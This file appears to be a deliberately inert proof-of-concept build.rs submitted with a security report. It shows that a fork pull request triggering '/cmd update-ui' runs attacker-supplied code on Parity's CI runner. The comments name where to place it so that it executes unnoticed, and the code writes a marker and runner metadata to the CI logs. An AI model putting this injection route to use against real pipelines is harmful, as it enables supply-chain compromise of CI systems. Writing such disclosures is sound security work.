// Minimal proof-of-execution payload for the /cmd update-ui finding.
//
// Deliberately inert. It proves that this file executed as a build script on
// Parity's CI runner, and does nothing else:
//   - no network access
//   - no reading of credentials, tokens, environment secrets or other files
//   - no modification of any Parity asset
//
// Drop this in at a crate root compiled by scripts/update-ui-tests.sh, e.g.
//   substrate/primitives/runtime-interface/build.rs
// Cargo auto-detects it there with no Cargo.toml change, so `--locked` still passes.

use std::io::Write;

fn main() {
    let marker = "POC-EXECUTED-VIA-CMD-UPDATE-UI";

    // 1. Appears in the cargo build output in the public CI log.
    println!("cargo:warning={marker}");

    // 2. Appears in the workflow run's Summary page. This is the durable,
    //    screenshot-friendly evidence that the build script ran on the runner.
    if let Ok(summary_path) = std::env::var("GITHUB_STEP_SUMMARY") {
        if let Ok(mut f) = std::fs::OpenOptions::new()
            .append(true)
            .create(true)
            .open(summary_path)
        {
            let _ = writeln!(
                f,
                "\n## {marker}\n\n\
                 This line was written by an attacker-supplied `build.rs` during \
                 `cargo test`, triggered by `/cmd update-ui` on a fork PR.\n\n\
                 - runner: `{}`\n\
                 - workflow: `{}`\n\
                 - repository: `{}`\n\
                 - actor: `{}`\n",
                std::env::var("RUNNER_NAME").unwrap_or_else(|_| "unknown".into()),
                std::env::var("GITHUB_WORKFLOW").unwrap_or_else(|_| "unknown".into()),
                std::env::var("GITHUB_REPOSITORY").unwrap_or_else(|_| "unknown".into()),
                std::env::var("GITHUB_ACTOR").unwrap_or_else(|_| "unknown".into()),
            );
        }
    }
}
